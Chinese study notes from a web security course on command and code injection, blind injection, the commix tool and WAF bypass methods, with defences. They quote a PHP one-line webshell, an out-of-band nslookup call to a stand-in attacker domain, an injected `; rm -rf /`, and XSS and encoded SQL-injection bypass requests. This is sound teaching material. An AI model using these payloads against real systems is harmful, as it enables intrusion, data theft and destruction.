| **`&&`** | `cmd1&&cmd2` | 命令操作符，**`cmd2` 在 `cmd1` 执行成功的情况下被执行** |

**只在基于 Unix 的系统中有效的字符**：

| 字符 | 构造 | 语义 |
|---|---|---|
| **`;`** | `cmd1;cmd2` | 命令之间的**分隔符**，**无论 `cmd1` 是否执行成功，都会执行 `cmd2`** |

> [!warning] 记忆锚点
> - "**无条件执行**"：`|`、`&`、`;`
> - "**条件执行**"：`||`（前一个失败才执行）、`&&`（前一个成功才执行）

#### 代码注入（p222-p223）

**原理**：系统设计者会给用户一个数据的输入源，然后调用其中的数据去实现想要的功能。**可是设计者没想到的是，用户输入的内容除了数据还有恶意代码。这种对恶意代码的防范不到位导致的恶意代码执行，就是代码注入。**

**PHP 留言板示例（后端）**：

```php
$MessageFile = "messages.out";
if ($_GET["action"] == "NewMessage") {
 $name = $_GET["name"];
 $message = $_GET["message"];
 $handle = fopen($MessageFile, "a+");
 fwrite($handle, "<b>$name</b> says '$message'<hr>\n");
 fclose($handle);
 echo "Message Saved!<p>\n";
}
else if ($_GET["action"] == "ViewMessages") {
 include($MessageFile);
}
```

**攻击载荷（URL 编码形式）**：

```text
message=%3C?php%20system(%22/bin/ls%20-l%22);?%3E
```

**解码后**：`<?php system("/bin/ls -l");?>`

**效果**：**这段恶意代码会在用户使用 `ViewMessages` 功能时执行**，在 `/bin/` 目录下运行 `ls -l` 命令，输出该目录下的文件和对应的权限。

> [!note] 成因链
> `fwrite` 把用户输入**原样写入** `messages.out` → 之后 `include($MessageFile)` **把该文件当 PHP 代码包含执行**。
> 即：**数据通道与代码通道共用同一个文件**——这是 **文件包含** 与代码注入的交叉点。

#### Eval 注入（p223-p224）

**原理**：**动态代码中，如果没有对指令进行正确地处理，就会出现 Eval 注入问题。主要是由于 `eval()` 函数引起，该函数允许在一行中执行多条命令。这给了攻击者可乘之机，它允许攻击者执行任意代码。**

**Perl CGI 示例（原文原样）**：

```perl
use CGI qw(:standard);
sub config_file_add_key {
 my ($fname, $key, $arg) = @_;
 # code to add a field/key to a file goes here
}
sub config_file_set_key {
 my ($fname, $key, $arg) = @_;
 # code to set key to a particular file goes here
}
sub config_file_delete_key {
 my ($fname, $key, $arg) = @_;
 # code to delete key from a particular file goes here
}
sub handleConfigAction {
 my ($fname, $action) = @_;
 my $key = param('key');
 my $val = param('val');
 # this is super-efficient code, especially if you have to invoke
 # any one of dozens of different functions!
 my $code = "config_file_$action_key(\$fname, \$key, \$val);";
 eval($code);
}
$configfile = "/home/cwe/config.txt";
print header;
if (defined(param('action'))) {
 handleConfigAction($configfile, param('action'));
} else {
 print "No action specified!\n";
}
```

**设计意图**：脚本想要获取 `action` 参数的值，并基于参数值的不同来选择调用的功能，可调用的功能包括 `config_file_add_key()`、`config_file_set_key()`、`config_file_delete_key()`。

**攻击载荷**：攻击者可以在 `action` 参数中提供其他值，例如 **`add_key(",","); system("/bin/ls");`**

**拼接结果**：`handleConfigAction()` 中的参数将变为：

```perl
config_file_add_key(",","); system("/bin/ls");
```

→ **除了预期之内的 `config_file_add_key(",",");` 会执行，攻击者的恶意命令 `system("/bin/ls");` 也会生效。**

#### 各语言的危险命令执行 API（p224，必背表）

| 语言 | 危险函数 / API |
|---|---|
| **Java** | **`Runtime.exec()`** |
| **C / C++** | **`system`、`exec`、`ShellExecute`**（均调用自己参数中的命令去执行） |
| **Python** | **`exec`、`eval`、`os.system`、`os.popen`、`subprocess.popen`、`subprocess.call`** |
| **PHP** | **`system`、`shell_exec`、`exec`、`proc_open`、`eval`** |

**Java `Runtime.exec()` 示例（Linux 下调用系统命令）**：

```java
String [] cmd={"/bin/sh","-c","ln -s exe1 exe2"}; 
Process proc =Runtime.getRuntime().exec(cmd);
```

> [!warning] 原文强调
> **"Eval 是一个非常危险可怕的 API，所以在开发或者代码审计的时候，我们需要格外注意它。"**
> **"在用对应语言进行开发时，要特别留意这些函数，否则将会造成严重后果。"**

#### 一句话木马 vs Eval 注入（p224-p225）

**一句话木马（原文原样）**：

```php
<?php @eval($_POST['attack']);?>
```

**把 `attack` 的值设为 `echo 'a';` 后**：

```php
<?php @eval("echo 'a';"); ?>
```

**二者区别（原文明确）**：

| | 一句话木马 | Eval 注入 |
|---|---|---|
| **eval 来源** | **攻击者上传的恶意文件中的 eval 函数** | **应用本身设计不严谨的 eval 函数** |
| **前置条件** | **需要利用文件上传漏洞**，把木马先上传到目标网站 | **不需要提前上传恶意文件** |
| **触发方式** | 用 POST 方式传入 `attack` 的值访问该木马文件 | 直接通过应用自身的参数触发 |

> [!note] 原文提醒
> "你可能会误认为它是一句话代码，事实上它和一句话木马不是一回事。"
> **共同点**：都可以利用 `eval` 函数来实现命令的注入。

#### 命令盲注（p225-p226）

**定义**：**盲注意味着网络应用在 HTTP 响应中不返回我们注入的命令的输出结果**，但我们仍可以通过不同的方法来利用这个注入漏洞。

**三种解决方案**：

| 方案 | 原理 | 原文示例 |
|---|---|---|
| **① 时延注入** | 帮助我们**确定注入漏洞是否存在**。如果观察到应用是在**我们设置的时延之后**进行响应的，那么**尽管无法获得注入命令的输出值，也可以确定注入漏洞确实存在** | — |
| **② 文件输出** | 在 HTTP 响应中无法获取到的注入命令输出结果，**可以通过其他方式获得**——**将输出写入一个允许访问的静态资源下的文件里**，写入之后访问该文件即可获得输出 | 见下 |
| **③ 带外注入** | 注入命令使用 **`nslookup`** 命令对指定的域名进行 **DNS 查询**；**攻击者可以观察到指定查找的发生过程**，从而判断命令注入是否成功 | 见下 |

**文件输出示例**：

```bash
#应用允许访问的静态资源目录为 ‘/var/www/static/whoami.txt’。
#我们可以构造恶意命令为：
& whoami > /var/www/static/whoami.txt &
#之后我们就可以访问 'https://vulnerable-website.com/whoami.txt'来访问该文件获取我们注入
```

**带外注入示例**：

```bash
#假设攻击者有一个’kgji2ohoyw.web-attacker.com‘网址。
#注入的命令如下
& nslookup kgji2ohoyw.web-attacker.com &
```

> [!note] 三种盲注方案的适用逻辑
> - **时延注入**：只回答"**有没有洞**"（是/否）；
> - **文件输出**：回答"**结果是什么**"（要有可写且可读的静态目录）；
> - **带外注入**：回答"**有没有洞**"，且**不依赖应用自身的响应通道**（最通用）。
> 与第 13 讲 **SQL注入** 的"时间盲注 / DNS 带外注入"完全同构。

#### 实战：commix（p226-p228）

| 属性 | 值 |
|---|---|
| 工具名 | **commix** —— 名字含义为 **command injection exploiter**（命令注入利用工具） |
| 性质 | **开源工具**，用于测试网络应用是否存在**基于命令注入的漏洞** |
| 特点 | **自动检测**，不需要太多手动操作；**当它检测出注入的存在时，可以返回一个服务器上的 shell** |
| 语言 / 平台 | 用 **Python** 编写，可在 **Linux、Mac 以及 Windows** 系统中运行 |
| 获取 | `GitHub - commixproject/commix: Automated All-in-One OS Command Injection Exploitation Tool.` |
| 靶场 | 谜团中的"极客时间课程——命令注入靶场" |

**获取用法**：

```bash
python commix.py -h
```

**常用选项与参数（原样保留）**：

```text
Target:
#该选项必须被配置，用来定义目标的地址。
-u  URL            目标地址
Request:
#这些选项可以被用来明确如何链接到目标地址。
-d  DATA           通过POST方式上传的数据信息。
--host=HOST        设置HTTP主机信息。
--cookie=COOKIE    设置HTTP的cookie信息。
--user-agent=AGENT 设置HTTP的User-Agent信息。
Detection:
#这些选项用来设置检测方法
--level=LEVEL      设置检测的等级（1-3），默认为1。
```

**靶场代码（原文原样）**：

```php
<?php
 $cmd = $_GET["cmd"];
 if (isset($cmd))
 {
   system("echo ".$cmd);
 }
?>
```

**手工验证**：可以看到，**传入到参数 `cmd` 并没有被限制**，可以用值为 **`cmd=3|pwd`** 的 payload 实现命令注入，打开页面发现 **`/var/www/html`** 已经输出了注入命令的结果。

**工具检测**：

```bash
#使用commix -u指定要进行测试的地址。
commix -u http://{yourdomain}.app.mituan.zone/index.php?cmd=3
```

**交互流程**：系统会问用户**是否知道系统类型**（因为需要根据不同的系统使用不同的探测方式）——本例靶场是 **Unix** 靶场，所以选择 Unix；之后系统会问**是否需要弹出 shell**，选择是之后就可以执行想要的命令。

#### 安全实践（p228）

###### 对于操作系统命令注入的防范

> [!note] 最有效的方法
> **"到目前为止，防止操作系统命令注入漏洞最有效的方法，就是阻止应用层代码调用操作系统命令。"**

**如果必须调用（无法避免）**：**必须执行强输入验证**，例如：
- **白名单验证**；
- **输入字符类型限制**等操作。

###### 对于代码注入的防范

| 阶段 | 措施 |
|---|---|
| **应用设计阶段** | 让应用在类似**沙箱环境**中运行代码，**该环境在进程和操作系统之间要有严格的界限**。这样可以限制它对操作系统的影响，**阻止它执行操作系统命令** |
| **实施阶段** | 在输入验证中**使用白名单策略**来进行输入验证，从而降低代码注入的可能性 |

#### 总结与思考题（p229）

**本讲脉络**：
1. **操作系统命令注入**——可以使用它获取信息或进行破坏；
2. **特殊字符实现命令注入**——介绍了多种特殊字符和它们适用的系统；
3. **代码注入**及其中的实例 **Eval 注入**，并列举了很多命令执行函数；
4. **命令注入 vs 一句话木马**的区别（一句话木马需要提前上传恶意文件，命令注入不需要）；
5. **命令盲注**——三种方案：时延注入、带外注入、文件输出；
6. **实战**——利用 **commix** 实现命令注入的检测；
7. **防范**——操作系统命令注入与代码注入，**主要方案都是用白名单验证来拦截恶意输入**。

> [!question] 思考题（原文）
> **命令注入和 SQL 注入最主要的区别是什么？**

> [!note] 留言回答（读者 E-N，p230）
> **"两种注入最主要的区别的话，我想应该是面向的对象不同，一个是针对操作系统，一个是针对数据库，因此最终能实现的效果也不尽相同。"**

---

### 19 失效的输入检测（上）：攻击者有哪些绕过方案？（p231）

> [!tip] 本讲定位
> 用"**安检**"做隐喻：乘坐交通工具要经过安检，但**这种安全检查也不是万能的**——比如进地铁站的时候不会检查衣服口袋里的物品。
> **对于一个交互的系统来说，同样也需要对输入进行安全检查，也同样很难做到万无一失。**
> 本讲 + 第 20 讲覆盖 **6 种**失效的输入检测：① 不安全的输入检查 ② 中间件的输入输出 ③ 不安全的映射 ④ 编码及转义 ⑤ 编码及混淆 ⑥ WAF 及绕过（本讲讲前 5 种，第 20 讲讲第 6 种）。

#### 什么是失效的输入检测（p231）

**成因链**：交互系统的输入可能来自**用户的输入或者其他系统的传递** → 系统获得预期内的输入信息后，**将它们当作参数，运行相应的命令**来实现功能 → **如果忽略了对输入的验证或者验证得不够充分**，在攻击者的恶意操作下，系统就会接收到**预期之外的数据**，进而随着命令的运行让攻击者实现目标。

**六种类型（p232）**：**不安全的输入检查、中间件的输入输出、不安全的映射、编码及转义、编码及混淆、WAF 及绕过**。

#### ① 不安全的输入检查（p232）

**成因**：**当一个产品需要接收数据的输入时，却没有正确地对这些输入进行验证。**

**难点**：解决方案看起来简单（开发者只需要对输入数据进行安全性验证），**但难点在于——如果安全性验证不够充分，攻击者就可以将输入构造成安全人员意料之外的形式**，导致系统接收到意料之外的恶意输入。

**危险程度**：**攻击者甚至可以借此实现任意命令的执行。**

**示例：消费行为（Java）**

```java
public static final double price = 20.00;
# 用户可以自由指定购买商品的数量
int quantity = currentUser.getAttribute(“quantity”);
# 计算总价
double total = price * quantity;
chargeUser(total);
```

**问题**：**商品单价的值用户是无法修改的，但没有对购买数量的值进行限制**。这时候，如果攻击者提供一个**负值**，那么他就**不用进行消费，反而还能获得相应的收入**。

> [!warning] 易错点：校验"你能改的"，却忘了校验"你以为你不能改的"
> 开发者常把"不可修改的字段"（如 price）当成了安全边界，而忽略了**同一次请求里其他可控字段**（如 quantity）的语义约束。
> → **业务规则校验（数量 ≥ 0、金额 ≥ 0）属于输入验证的一部分**，不能只做"类型/格式"验证。

#### ② 中间件的输入输出（p232-p233）

**成因**：一个系统通常由多个组件构成。**上游组件在接收到外部输入后，会将它传给中间件来构建部分命令、数据结构或记录，然后就将它们发送给下游组件。**
**需要注意的是，中间件并不能正确地处理这些输入中的特殊元素。这种失效的输入检测问题，就是中间件的输入输出问题。**

**示例（C 语言）**：

```c
int main(int argc, char** argv) {
 char cmd[CMD_MAX] = "/usr/bin/cat";
 strcat(cmd, argv[1]);
 system(cmd);
}
```

**触发条件与后果（原文逐步推演）**：
1. **如果这个程序是以 root 权限运行的**，那么对 `system()` 的调用**也会以 root 权限执行**；
2. 如果用户传入的参数是标准的文件名，调用会按预期工作；
3. **如果攻击者传递了一个恶意输入，比如一个 `; rm -rf /` 形式的字符串**，那么对 `system()` 的调用会**因为缺少参数而无法执行 `cat` 命令**，从而运行恶意命令，**递归删除根分区的内容**。

**原文对成因的两段定性**：
- **首先**，在**输入检查**就存在问题，导致该输入没有被拦截；
- **其次**，中间件**没有对这部分信息进行过滤处理，直接将接收到的恶意参数当成了命令来执行**，造成了严重后果。

> [!warning] 关键结论
> 中间件的输入输出问题**危害性极大，攻击者可以凭此实现任意命令的执行**。
> 它的本质是——**校验的责任在组件之间被"甩锅"了**：上游以为中间件会过滤，中间件以为上游已过滤。
> → 防御要求：**每一层都独立做校验，不能依赖上游**（呼应第 02 讲"客户端的检查都要在服务端再做一次"）。

#### ③ 不安全的映射（p233-p234）

**成因**：**当应用程序需要使用带有映射的外部输入来选择要执行的代码时，却没有充分验证这些外部输入是否合法，这时候攻击者就可以将恶意文件上传到应用会执行的位置。**

> 原文定性：**"这对于应用来说是毁灭性的漏洞，非常危险。"**

**重构前（不使用映射，if/else 版，原文原样）**：

```java
String ctl = request.getParameter(“ctl”);
Worker ao = null;
// 判断是否ctl参数中是Add字符串
if (ctl.equals("Add"))
{
 ao = new AddCommand();
}
// 判断是否ctl参数中是Modify字符串
else if (ctl.equals("Modify"))
{
 ao = new ModifyCommand();
}
else {
 throw new UnknownActionError();
}
ao.doAction(request);
```

**重构后（使用映射，看起来更优雅，实则引入漏洞）**：

```java
String ctl = request.getParameter("ctl");
Class cmdClass = Class.forName(ctl + "Command");
Worker ao = (Worker)cmdClass.newInstance();
ao.doAction(request);
```

**重构带来的优势（原文列举）**：
1. 代码更加简洁了；
2. `if/else` 块也消失了；
3. **在不修改命令调度程序的情况下，也可以添加新的命令类型**。

**漏洞所在**：
- 攻击者可以**先利用 `Worker` 接口创建一个类，然后使用它们**；
- **这里创建的类是没有限制的**，它是由**攻击者控制的参数 `ctl`** 所决定；
- **攻击者可以利用创建的这个类去执行恶意命令。**

> [!warning] 反直觉结论：**"优雅的重构"会引入漏洞**
> 这是本讲最值得记住的一条。`if/else` 版本虽然不优雅，但它**天然带白名单**（只认 `Add`/`Modify`，其它抛异常）；
> 改成 `Class.forName(ctl + "Command")` 后，**白名单被换成了"任意类名拼接"**——外部输入直接进入了**类加载器**。
> → 教训：**把"枚举判断"改成"动态解析"时，必须显式补回白名单**。这与 **反序列化漏洞** 的成因（外部输入决定要实例化的类）高度同构。

#### ④ 编码及转义（p234-p237）

**原理**：软件为了与另一个组件通信，会准备要发送的消息。**它的结构需要符合通信协议的要求，如果数据的编码或转义过程中发生丢失或者执行错误，就可能会导致消息的结构发生变化。**
**不正确的编码或转义，可能允许攻击者将发送的正常命令更改为恶意命令。**

**结构化消息示例**：

```text
“GET/index.html HTTP/1.1”是一个结构化消息，其中包含一个命令（“GET”）和一个参数（“/index.
```

**攻击形成条件**：如果应用程序**使用攻击者提供的输入来构建结构化消息，而没有正确编码或转义**，那么攻击者就可以**在这条消息中插入特殊字符，导致数据被解释为控制信息**。因此，**接收输出的组件，将会执行错误的操作**。

###### 聊天应用示例（p235-p237）

**场景设定**：
- 一个聊天应用程序，**前端 Web 应用程序与后端服务器之间要通信**；
- **后端是不执行身份验证或授权的遗留代码**，所以必须在前端实现这个功能；
- 聊天协议规定**只支持两个命令 `SAY` 和 `BAN`**，而且 **`BAN` 命令只有管理员才可以使用**；
- **每个参数必须由一个空格分隔**；
- 原始输入经过 **URL 编码**；
- **消息协议允许在一行中执行多个以 `｜` 分隔的命令**。

**后端代码（Perl，原样保留）**：

```perl
$inputString = readLineFromFileHandle($serverFH);
# generate an array of strings separated by the "|" character.
@commands = split(/\|/, $inputString);
foreach $cmd (@commands) {
 # separate the operator from its arguments based on a single whitespace
 ($operator, $args) = split(/ /, $cmd, 2);
 
 $args = UrlDecode($args);
 if ($operator eq "BAN") {
   ExecuteBan($args);
 }
 else if ($operator eq "SAY") {
   ExecuteSay($args);
 }
}
```

**前端代码（Perl，原样保留）**：

```perl
$inputString = GetUntrustedArgument("command");
($cmd, $argstr) = split(/\s+/, $inputString, 2);
/# removes extra whitespace and also changes CRLF's to spaces/
$argstr =~ s/\s+/ /gs;
$argstr = UrlEncode($argstr);
if (($cmd eq "BAN") && (! IsAdministrator($username))) {
die "Error: you are not the admin.\n";
}
/# communicate with file server using a file handle/
$fh = GetServerFileHandle("myserver");
print $fh "$cmd $argstr\n";
```

**攻击载荷**：

```text
SAY hello world|BAN user12
```

**攻击过程（原文逐步推演）**：
1. **虽然协议和后端都允许在一个请求中发送多个命令，但前端只打算发送一个命令**；
2. 攻击者提供 `SAY hello world|BAN user12`，**前端会看到这是一个 `SAY` 命令**，`$argstr` 就为 `hello world | BAN user12`；
3. **由于命令是 `SAY`，对 `BAN` 命令的检查会失败**（权限检查只对"整条第 1 个命令"生效）；
4. 前端会向后端发送 **URL 编码的命令**：

```text
SAY hello%20world|BAN%20user12
```

5. **后端就会把这个解析为如下两条命令来运行**：

```text
SAY hello world
BAN user12
```

> [!warning] 关键结论：为什么能绕过权限检查
> **根本原因是 `UrlEncode` 函数可能会留下 `｜` 字符**——`｜` 被当作"参数内容"编码进了 `argstr`，而**没有被编码为分隔符的转义形式 `%7C`**。
> **原文明确修复方案**：**"如果前端使用正确的编码将 `｜` 编码为 `%7C`，那么后端将只处理一个命令。"**
> 原文定性：**"这就是一个典型的编码错误导致的输入验证失效的例子。"**

> [!note] 这与第 07 讲 **弱编码** 是同一个根因
> 第 07 讲的宽字节注入是"**编码转换把转义符吃掉**"，本例是"**编码没把分隔符吃掉**"。
> 共同教训：**编码/转义必须在"能区分数据与控制的那一层"完成，且要与下游的解析规则严格对齐。**

#### ⑤ 编码及混淆（p237-p238）

**原理**：**除了编码及转义，攻击者还可以通过编码混淆攻击来逃避输入的检查，为攻击区注入有害负载。这种攻击方式，就叫做编码及混淆。**

**背景**：客户端和服务器会使用各种不同的编码在系统之间传递数据，**而当它们想要使用数据时就需要首先对其进行解码**。

**攻击要点**：**在构建攻击时，我们需要考虑有害负载的注入位置。如果可以根据关联环境推断出输入是如何被解码的，那么我们就可以知道，要用什么方式对有害负载进行编码。**

**URL 保留字符示例**：
- 在 URL 中，有一系列**具有特殊含义的保留字符**。例如 **`&` 用作分隔符**，可以分隔查询字符串中的参数；
- 基于 URL 的输入可能包含这些字符，比如用户搜索 **`Fish & Chips`**；
- **浏览器会自动对任何可能导致解析器歧义的字符进行 URL 编码**——用 `%` 字符和它们的**二位十六进制代码**替换它们，成为 **`[…]/?search=Fish+%26+Chips`**，来确保 `&` 不会被误认为是分隔符。

**服务端自动解码带来的绕过机会**：
- **任何基于 URL 的输入在分配给相关变量之前，都会在服务器端自动进行 URL 解码**；
- 这意味着，**就大多数服务器而言，查询参数中的 `%22`、`%3D` 和 `%3E` 等序列分别与 `"`、`<` 和 `>` 字符同义**；
- 也就是说，**我们可以通过 URL 注入 URL 编码的数据，它通常仍会被后端应用程序正确解释**；
- **有时，我们可能会发现，WAF 等在检查你的输入时，无法正确地对你的输入进行 URL 解码。在这种情况下，我们只需对列入黑名单的任何字符或单词进行编码，就可以将有害负载绕过检测，发送给后端应用程序，实现攻击行为。**

**XSS 场景**：在 **XSS** 注入中，我们经常需要输入 `<script>` 进行攻击，但是往往输入检测会将它拦截，这时就可以对它进行**编码混淆**。

> [!warning] 原文缺失（如实标注）
> 第 237 页末尾"将它改为："之后原文给出一个代码块，但**该代码块内容为空（语料中缺失）**，无法还原具体的混淆写法。**原文此处内容缺失，不做编造。**
> 可确认的只是原理：把 `<script>` 改写成某种编码/混淆形式以绕过输入检测。

> [!note] 编码及转义 vs 编码及混淆（原文 p238 的辨析，高频考点）
> | | 编码及转义 | 编码及混淆 |
> |---|---|---|
> | **根因** | 系统**没有对特殊字符做转义处理**，使攻击者可以借助这些特殊字符实现攻击 | 系统**只对一些危险的字符串进行了限制，却没有对这些字符对应的混淆编码进行拦截** |
> | **攻击者手段** | 利用"漏转义"让数据变成控制信息 | 把恶意输入**混淆编码**后再上传 |
>
> 两者都是编码相关问题，**区别在于一个是"该转义的没转义"，一个是"只拦明文、不拦编码"。**

> [!info] 建议复习原书图表：第 238 页 - 失效的输入检测思维导图（作者自绘）
> 一句话概括：该图把本讲的 5 种类型（不安全的输入检查 / 中间件的输入输出 / 不安全的映射 / 编码及转义 / 编码及混淆）按成因分支组织；
> 核心结论是**这 5 种都属于"校验点与数据最终被使用的点不在同一层"**——要么校验太靠前（前端/上游），要么校验用的表示形式（明文）与最终被解释的形式（解码后）不一致。

#### 总结与思考题（p238-p239）

**五类回顾**：
- **不安全的输入检查**：应用没有正确地过滤用户的输入，使攻击者用精心设计的恶意输入成功攻击；
- **中间件的输入输出**：应用的中间组件在接收到其他组件的输入数据时，**没有正确地对这个输入进行过滤**。**危害性极大，攻击者可以凭此实现任意命令的执行**；
- **不安全的映射**：发生在**应用程序需要执行外部文件，而这个外部文件可以由攻击者上传**的情况下——主要是**应用程序没有对这个外部文件进行足够的限制**；
- **编码及转义 / 编码及混淆**：见上表。

> [!question] 思考题（原文）
> 学完这一讲，请你思考下，**失效的输入检测问题的核心到底是什么呢？你能想到什么好办法解决这一类问题吗？**

### 20 失效的输入检测（下）：攻击者有哪些绕过方案？（p241）

> [!abstract] 本讲主线
> 承接第 19 讲的 5 种失效输入检测，本讲展开第 6 种、也是最复杂的一种：**WAF 及绕过**。核心命题是——**WAF 绕过与反绕过的对抗，本质上是"WAF 与服务端对同一份 HTTP 报文的解析结果不一致"**。围绕这条主线：9 种绕过方式 → 2 个案例（ReDoS、安全狗 V4.0）→ WAF 厂商的反制（解码引擎）→ 4 种漏洞检测方式。

#### 什么是 WAF（p241-p242）

| 维度 | 内容 |
| --- | --- |
| 全称 | WAF = Web Application Firewall，**Web 应用防火墙** |
| 定位 | 网站常用来保护 Web 应用安全的一种安全产品 |
| 主要功能 | 通过**检测客户端的请求内容**，拦截具有潜在危险性的请求 |
| 覆盖攻击 | SQL 注入、**XSS** 等常见 Web 攻击 |
| 部署现状 | 中、大型网站基本都部署了 WAF 产品 |

> [!note] 为什么渗透测试必须学 WAF 绕过
> 原文表述："对于一名渗透测试人员来说，如果没有掌握 WAF 的基本绕过方法，在渗透测试过程中就会举步维艰。" —— 从**防御视角**反推：WAF 不是银弹，它的拦截能力取决于"它能不能正确还原攻击者真正发出的内容"，这正是后面 9 种绕过的统一入口。

#### WAF 绕过的 9 种常见方式（p242，必背总表）

| # | 方式 | 一句话原理 | 关键载荷 / 操作 | 原文页码 |
| --- | --- | --- | --- | --- |
| 1 | HTTP 参数污染 | 同名参数 WAF 与后端取值不同 | `id=1&id=2&id=3` | p242 |
| 2 | HTTP Header 欺骗 | 伪造来源 IP 命中 WAF 白名单 | 改请求头为 `127.0.0.1` | p244 |
| 3 | HTTP 参数溢出 | 参数过多时 WAF 只检测前 N 个 | `a1=1&...&a100=<img src=x onerror=alert(/xss/)>` | p244 |
| 4 | HTTP 分块传输 | 分块长度标识处加注释，WAF 识别不出包 | `Transfer-Encoding: Chunked` | p244-p247 |
| 5 | HTTP 数据编码 | 指定罕见编码，服务端能解、WAF 不能解 | `charset=ibm037` | p247 |
| 6 | HTTP 协议未覆盖 | 替换 Content-Type 走 WAF 未覆盖的解析分支 | `x-www-form-urlencoded` → `form-data` | p248 |
| 7 | HTTP 畸形包 | 非标准 HTTP 包，服务端为兼容性尽力解析、WAF 不拦 | 畸形请求行 | p248 |
| 8 | HTTP 管道化 | 多个请求共用一个套接字，WAF 只检第一个 | `Connection: keep-alive` + 改写 `Content-Length` | p248 |
| 9 | HTTP 组合绕过 | 上述方式灵活组合，成功率更高 | — | p249 |

> [!info] 建议复习原书图表：第 242 页 - 图「WAF 绕过 9 种方式」
> 核心结论：9 种方式不是 9 个孤立技巧，而是同一思想在不同协议层的投影——**制造"服务端能解析、WAF 解析失败/跳过"的差异**。

##### ① HTTP 参数污染（p242-p243）

**原理**：HTTP 协议**允许同名参数存在**；若 WAF 对同名参数的处理方式不当，就会造成参数污染。

**触发条件**：WAF 与后端对同名参数取"第一个 / 最后一个"的策略不一致。

**载荷与解析差异**：

```text
提交参数：id=1&id=2&id=3
WAF 解析结果：id = 1
后端解析结果：id = 3
→ 攻击者把攻击内容放在第 3 个参数，即可绕过 WAF 检测
```

> [!warning] 时效性（原文明确）
> "这种绕过方法非常经典，不过因为 WAF 的更新维护，**这个方法现在已经基本行不通了**。但我们还是可以从这个例子学习绕过的思路。" —— 复习时重点记**思路**，不要指望实战可用。

> [!info] 建议复习原书图表：第 243 页 - 图「各个服务器对同名参数的解释方法」
> 核心结论：不同中间件（ASP/ASP.NET/PHP/JSP…）对同名参数的取值规则并不统一，这张表是参数污染能否成功的**查表依据**，用到时查阅即可，不必死记。

##### ② HTTP Header 欺骗（p244）

**原理**：有的 WAF 会根据**内置白名单策略**放行特定来源的请求包（例如放行来源为本地 IP 的请求）。

**触发条件**：WAF 信任 HTTP 头中携带的来源地址字段，且未校验该字段是否可伪造。

**攻击载荷 / 步骤**：
1. 用 BurpSuite 拦截请求；
2. 修改 HTTP 请求包头部中的**请求地址为 `127.0.0.1`**，伪造为应用的本地地址；
3. 重放 → 命中 WAF 白名单 → 绕过。

**修复方案**：WAF 侧不能把"请求头里写的 IP"当作可信来源；应以**真实 TCP 连接对端 IP**为准，并对 `X-Forwarded-For` 等代理头做逐跳校验与可信代理白名单。

##### ③ HTTP 参数溢出（p244）

**原理（性能取舍导致的盲区）**：出于性能考虑，对参数非常多的请求，一些 WAF **只会检测其中一部分（例如前 100 个）参数**；另外，一些 WAF 对**超长数据包也会跳过检测**。

**触发条件**：WAF 存在"检测数量上限"或"包体长度上限"。

**载荷（原文原样）**：

```bash
# 原始请求：XSS Payload 被拦截
curl -v -d 'a=<img src=x onerror=alert(/xss/)>' xxx.com

# 参数个数增加到 100 个之后，带着 XSS Payload 就不再被拦截
curl -v -d 'a1=1&a2=2&......&a100=<img src=x onerror=alert(/xss/)>' xxx.com
```

**检测/利用步骤**：先用单个恶意参数确认被拦截 → Fuzz 参数个数定位阈值（案例中为 100）→ 用无关参数"占位"，把真正的恶意参数放到后面 → 重放验证。

**修复方案**：WAF 侧取消"只检测前 N 个参数"的硬截断，或至少对**超长/超多参数请求采取保守策略（直接拦截或全量检测）**，而不是放行。

##### ④ HTTP 分块传输（p244-p247）

**原理**：分块传输是一种传输编码，把报文分割成若干个大小已知的"块"进行传输。用 BurpSuite 将请求报文中的 `Transfer-Encoding` 字段指定为 `chunked` 值，即可声明采用分块传输，把一个完整的攻击数据分割成若干份，**WAF 由于无法匹配到完整的攻击特征值**就可能被绕过。

**关键补充（原文重点）**：几乎所有可以识别 `Transfer-Encoding` 数据包的 WAF，**都没有处理分块数据包中长度标识处的注释**。这意味着，如果在分块数据包中加入注释，WAF 就识别不出这个数据包。

**靶场代码（原文原样）**：

```php
<?php
header("Content-Type: text/html;charset=utf-8");
$id = $_REQUEST["id"];
if ($id){
   echo $id;
   }
?>
```

**步骤 1：直接 GET 传参，被 WAF 拦截**

```text
1 and 1=1
```

**步骤 2：改用分块传输**

```http
POST /xxxxxx.php HTTP/1.1
......
Transfer-Encoding: Chunked
1;
i
d
=1
5
a
6
nd
2
1=1
0
```

**步骤 3：观察响应** → 页面输出 `1`，说明该 payload **已经不再被拦截**。

> [!note] 分块报文读法（复习提示）
> 上面这段原文以"每块长度 + 内容"的形式逐行列出：`1;` 表示块长度 1（分号后为块扩展/注释位置，正是 WAF 未处理之处），随后 `i`、`d`、`=1` 等为被切碎的 `id=1 and 1=1`，末尾 `0` 为结束块。理解"**长度标识处可加注释**"这一点，比记住具体分块写法更重要。

##### ⑤ HTTP 数据编码（p247-p248）

**原理**：用 BurpSuite 修改报文头 `Content-Type`，指定一个**特殊编码**（例如 `ibm037`、`ibm500`、`cp875`、`ibm1026` 等不常见编码），就可能使**服务器可以正常解析但 WAF 无法解析**请求包内容，继而绕过 WAF 检测。

**载荷（原文原样，aspx 示例）**：

```http
# 这是未经特殊编码的原始请求
POST /sample.aspx?id1=something HTTP/1.1
HOST: victim.com
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Content-Length: 41
id2=‘union all select * from users—

# 经过 ibm037 编码，可转化为下面的请求，从而绕过 WAF
POST /sample.aspx?%89%84%F1=%A2%96%94%85%A3%88%89%95%87 HTTP/1.1
HOST: victim.com
Content-Type: application/x-www-form-urlencoded; charset=ibm037
Content-Length: 115
%89%84%F2=%7D%A4%95%89%96%95%40%81%93%93%40%A2%85%93%85%83%A3%40%5C%40%86%99%96
```

> [!warning] 原文笔误标注
> 原始请求中的 `id2=‘union all select * from users—` 结尾用的是破折号 `—`（应为注释符 `--`），且多处使用了中文引号 `‘`。此处**按原文原样保留**，复习时请自行还原为 `--` 与英文引号。另外编码后 `%89%84%F2=...` 一行在原文中被截断（末尾停在 `%86%99%96`），属 PDF 提取时的换行截断，非完整载荷。

##### ⑥ HTTP 协议未覆盖（p248）

**原理**：修改**参数提交方式**，导致 WAF 使用错误的方式检测请求内容，从而绕过检测。

**4 种常见 Content-Type 回顾**：`text/html`、`application/json`、`application/x-www-form-urlencoded`、`multipart/form-data`。

**触发条件**：有的 WAF **未覆盖 `form-data` 协议**，或检测到 `form-data` 后**只当作文件上传来检测**。但 form-data 不仅能支持文件上传，**还能支持传键值对**。

**利用步骤**：在 `x-www-form-urlencoded` 下被拦截的数据包 → 将 `Content-Type` 改为 `form-data` → 绕过一部分 WAF。

##### ⑦ HTTP 畸形包（p248）

